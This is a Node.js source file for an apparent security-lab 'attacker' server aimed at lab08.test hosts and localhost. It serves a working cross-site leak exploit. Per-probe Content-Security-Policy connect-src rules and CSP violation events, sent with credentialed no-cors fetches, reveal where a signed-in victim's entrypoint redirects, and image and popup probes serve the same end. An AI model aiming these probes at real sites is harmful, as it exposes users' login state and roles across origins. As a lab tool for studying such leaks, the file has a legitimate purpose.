const http = require("http");

const PORT = Number(process.env.PORT || 3000);
const TARGETS = {
  guest: "http://guest.lab08.test:8080",
  user: "http://user.lab08.test:8080",
  admin: "http://admin.lab08.test:8080",
  landing: "http://landing.lab08.test:8080"
};
const LOCAL_TARGETS = {
  guest: "http://127.0.0.1:5208",
  user: "http://127.0.0.1:5308",
  admin: "http://127.0.0.1:5408",
  landing: "http://127.0.0.1:5508"
};
const PROBES = [
  { probeId: "probe-a", allow: "guest" },
  { probeId: "probe-b", allow: "user" },
  { probeId: "probe-c", allow: "admin" },
  { probeId: "probe-d", allow: "landing" }
];
const PROBE_BY_ID = new Map(PROBES.map((probe) => [probe.probeId, probe]));

function html(body, extraHeaders = {}) {
  return {
    status: 200,
    headers: {
      "Content-Type": "text/html; charset=utf-8",
      "Cache-Control": "no-store",
      "X-Content-Type-Options": "nosniff",
      ...extraHeaders
    },
    body
  };
}

function probeScript() {
  return `
    async function wait(ms) {
      return new Promise((resolve) => setTimeout(resolve, ms));
    }

    window.runCspProbe = async function runCspProbe(victimUrl) {
      const startedAt = performance.now();
      const violations = [];
      const handler = (event) => {
        violations.push({
          blockedURI: event.blockedURI,
          effectiveDirective: event.effectiveDirective,
          violatedDirective: event.violatedDirective,
          disposition: event.disposition,
          originalPolicy: event.originalPolicy,
          elapsedMs: performance.now() - startedAt
        });
      };
      document.addEventListener("securitypolicyviolation", handler);
      let fetchOutcome = "pending";
      let errorName = null;
      try {
        await fetch(victimUrl, {
          mode: "no-cors",
          credentials: "include",
          cache: "no-store",
          redirect: "follow"
        });
        fetchOutcome = "resolved";
      } catch (error) {
        fetchOutcome = "rejected";
        errorName = error && error.name ? error.name : String(error);
      }
      await wait(75);
      document.removeEventListener("securitypolicyviolation", handler);
      return {
        surface: "csp-fetch-connect-src",
        directive: "connect-src",
        browserAction: "fetch no-cors with redirect follow",
        fetchOutcome,
        errorName,
        violations,
        elapsedMs: performance.now() - startedAt
      };
    };

    window.runResourceProbe = async function runResourceProbe(victimUrl) {
      const startedAt = performance.now();
      return new Promise((resolve) => {
        const img = new Image();
        let settled = false;
        const finish = (eventName) => {
          if (settled) return;
          settled = true;
          img.remove();
          resolve({
            surface: "resource-image-event",
            browserAction: "Image() load through redirect",
            eventName,
            elapsedMs: performance.now() - startedAt
          });
        };
        img.onload = () => finish("load");
        img.onerror = () => finish("error");
        img.referrerPolicy = "no-referrer";
        img.src = victimUrl;
        document.body.appendChild(img);
        setTimeout(() => finish("timeout"), 2500);
      });
    };

    window.runPopupProbe = async function runPopupProbe(victimUrl) {
      const startedAt = performance.now();
      const popup = window.open(victimUrl, "_blank", "noopener=false,width=360,height=240");
      await wait(500);
      let closed = null;
      let openerReadable = null;
      let locationReadable = null;
      let locationError = null;
      try {
        closed = popup ? popup.closed : null;
      } catch (error) {
        closed = "error";
      }
      try {
        openerReadable = popup ? popup.opener === window : null;
      } catch (error) {
        openerReadable = "error";
      }
      try {
        locationReadable = popup ? String(popup.location.href) : null;
      } catch (error) {
        locationReadable = false;
        locationError = error && error.name ? error.name : String(error);
      }
      try {
        if (popup && !popup.closed) popup.close();
      } catch (error) {
        // Closing a cross-origin popup may fail in some browsers; ignore for measurement.
      }
      return {
        surface: "navigation-popup-window",
        browserAction: "window.open to victim redirect endpoint",
        closed,
        openerReadable,
        locationReadable,
        locationError,
        elapsedMs: performance.now() - startedAt
      };
    };
  `;
}

function cp2Page() {
  const probesJson = JSON.stringify(PROBES.map((probe) => ({ probeId: probe.probeId })));
  return html(`<!doctype html>
    <html>
      <head>
        <meta charset="utf-8">
        <title>Lab08 CP2 Attacker</title>
        <style>
          body { font-family: system-ui, sans-serif; max-width: 980px; margin: 32px auto; line-height: 1.5; }
          button, input { font: inherit; padding: 6px 10px; }
          table { border-collapse: collapse; width: 100%; margin-top: 16px; }
          th, td { border: 1px solid #ddd; padding: 6px 8px; text-align: left; vertical-align: top; }
          code, pre { background: #f4f4f4; border-radius: 4px; padding: 2px 4px; }
          pre { overflow: auto; padding: 12px; }
          .panel { border: 1px solid #ddd; border-radius: 6px; padding: 16px; margin: 16px 0; }
          .muted { color: #555; }
        </style>
      </head>
      <body>
        <h1>Lab08 CP2 Attacker</h1>
        <div class="panel">
          <label for="samples">Samples</label>
          <input id="samples" type="number" min="1" max="50" value="10">
          <button id="run" type="button">Run raw measurement</button>
          <button id="copy-json" type="button">Copy raw JSON</button>
          <button id="download-json" type="button">Download raw JSON</button>
          <p class="muted">Sign in on the victim site first. This attacker page only probes the victim entrypoint with browser credentials and records browser-exposed signals. It does not infer the answer or filter rows.</p>
        </div>
        <div class="panel">
          <h2>Raw Observations Only</h2>
          <table>
            <thead>
              <tr>
                <th>Sample</th>
                <th>Probe ID</th>
                <th>CSP event</th>
                <th>Fetch</th>
                <th>Elapsed ms</th>
                <th>Blocked URI count</th>
                <th>Blocked URI</th>
                <th>Raw note</th>
              </tr>
            </thead>
            <tbody id="rows"></tbody>
          </table>
          <pre id="raw-json">[]</pre>
        </div>
        <div class="panel">
          <h2>Validation / not attacker-visible</h2>
          <p>Ground truth must be checked separately after the experiment. This page does not read observer logs, server logs, debug events, HAR, proxy logs, or Playwright network data.</p>
        </div>
        <script>
          const PROBES = ${probesJson};
          const victimUrl = location.hostname === "127.0.0.1" || location.hostname === "localhost"
            ? "http://127.0.0.1:5008/"
            : "http://victim.lab08.test:8080/";
          let latestRows = [];

          function cspEventStatus(signal) {
            const violations = Array.isArray(signal.violations) ? signal.violations : [];
            return violations.length > 0 ? "present" : "missing";
          }

          async function runSingleProbe(probeId, rid) {
            const frame = document.createElement("iframe");
            frame.hidden = true;
            frame.src = "/probe-csp.html?probe=" + encodeURIComponent(probeId);
            document.body.appendChild(frame);
            await new Promise((resolve, reject) => {
              frame.onload = resolve;
              frame.onerror = reject;
              setTimeout(() => reject(new Error("probe frame timeout")), 3000);
            });
            const signal = await frame.contentWindow.runCspProbe(victimUrl + "?rid=" + encodeURIComponent(rid));
            frame.remove();
            return signal;
          }

          function render(rows) {
            latestRows = rows;
            const tbody = document.getElementById("rows");
            tbody.textContent = "";
            for (const row of rows) {
              const tr = document.createElement("tr");
              const violations = Array.isArray(row.signal.violations) ? row.signal.violations : [];
              const blocked = violations.map((violation) => violation.blockedURI || "").join(", ");
              for (const value of [
                row.sampleId,
                row.probeId,
                row.cspEventStatus,
                row.signal.fetchOutcome,
                Math.round(Number(row.signal.elapsedMs || 0)),
                violations.length,
                blocked,
                row.rawNote
              ]) {
                const td = document.createElement("td");
                td.textContent = String(value);
                tr.appendChild(td);
              }
              tbody.appendChild(tr);
            }
            document.getElementById("raw-json").textContent = JSON.stringify(rows, null, 2);
          }

          document.getElementById("run").addEventListener("click", async () => {
            const count = Math.max(1, Math.min(50, Number(document.getElementById("samples").value) || 10));
            const rows = [];
            document.getElementById("run").disabled = true;
            try {
              for (let sample = 0; sample < count; sample += 1) {
                for (const probe of PROBES) {
                  const sampleId = "sample-" + String(sample + 1).padStart(3, "0");
                  const rid = "cp2-" + sampleId + "-" + probe.probeId + "-" + Date.now();
                  const signal = await runSingleProbe(probe.probeId, rid);
                  rows.push({
                    sampleId,
                    probeId: probe.probeId,
                    requestId: rid,
                    cspEventStatus: cspEventStatus(signal),
                    rawNote: "raw browser-observed row; no inference or filtering applied",
                    signal
                  });
                  render(rows);
                }
              }
            } finally {
              document.getElementById("run").disabled = false;
            }
          });

          document.getElementById("copy-json").addEventListener("click", async () => {
            await navigator.clipboard.writeText(JSON.stringify(latestRows, null, 2));
          });

          document.getElementById("download-json").addEventListener("click", () => {
            const blob = new Blob([JSON.stringify(latestRows, null, 2) + "\\n"], { type: "application/json" });
            const link = document.createElement("a");
            link.href = URL.createObjectURL(blob);
            link.download = "lab08-cp2-raw-observations.json";
            link.click();
            URL.revokeObjectURL(link.href);
          });
        </script>
      </body>
    </html>`);
}

function handle(req, res) {
  const url = new URL(req.url, "http://attacker.lab08.test");

  if (url.pathname === "/health") {
    res.writeHead(200, {
      "Content-Type": "application/json; charset=utf-8",
      "Cache-Control": "no-store"
    });
    res.end(JSON.stringify({ ok: true, service: "attacker" }));
    return;
  }

  if (url.pathname === "/" || url.pathname === "/cp2") {
    const page = cp2Page();
    res.writeHead(page.status, page.headers);
    res.end(page.body);
    return;
  }

  if (url.pathname === "/probe-csp.html") {
    const allowParam = url.searchParams.get("allow");
    const requestedProbeId = url.searchParams.get("probe")
      || (allowParam ? (PROBES.find((candidate) => candidate.allow === allowParam) || {}).probeId : null)
      || "probe-d";
    const probe = PROBE_BY_ID.get(requestedProbeId) || PROBE_BY_ID.get("probe-d");
    const allow = probe.allow;
    const allowedTargets = [
      TARGETS[allow] || TARGETS.landing,
      LOCAL_TARGETS[allow] || LOCAL_TARGETS.landing
    ].join(" ");
    const targetSources = [
      ...Object.values(TARGETS),
      ...Object.values(LOCAL_TARGETS)
    ].join(" ");
    const policy = [
      "default-src 'self'",
      `connect-src 'self' http://victim.lab08.test:8080 http://127.0.0.1:5008 http://localhost:5008 ${allowedTargets}`,
      `img-src 'self' http://victim.lab08.test:8080 http://127.0.0.1:5008 http://localhost:5008 ${targetSources}`,
      "script-src 'unsafe-inline'",
      "base-uri 'none'",
      "form-action 'self'"
    ].join("; ");
    const page = html(`<!doctype html>
      <html>
        <head><meta charset="utf-8"><title>Lab08 CSP Probe</title></head>
        <body>
          <h1>Lab08 CSP Probe</h1>
          <script>${probeScript()}</script>
        </body>
      </html>`, {
      "Content-Security-Policy": policy
    });
    res.writeHead(page.status, page.headers);
    res.end(page.body);
    return;
  }

  if (url.pathname === "/probe.html") {
    const page = html(`<!doctype html>
      <html>
        <head><meta charset="utf-8"><title>Lab08 Probe</title></head>
        <body>
          <h1>Lab08 Probe</h1>
          <script>${probeScript()}</script>
        </body>
      </html>`);
    res.writeHead(page.status, page.headers);
    res.end(page.body);
    return;
  }

  res.writeHead(404, {
    "Content-Type": "text/plain; charset=utf-8",
    "Cache-Control": "no-store"
  });
  res.end("not found\n");
}

function createServer() {
  return http.createServer(handle);
}

if (require.main === module) {
  createServer().listen(PORT, () => {
    console.log(`lab08 attacker listening on ${PORT}`);
  });
}

module.exports = {
  createServer,
  handle,
  PROBES
};
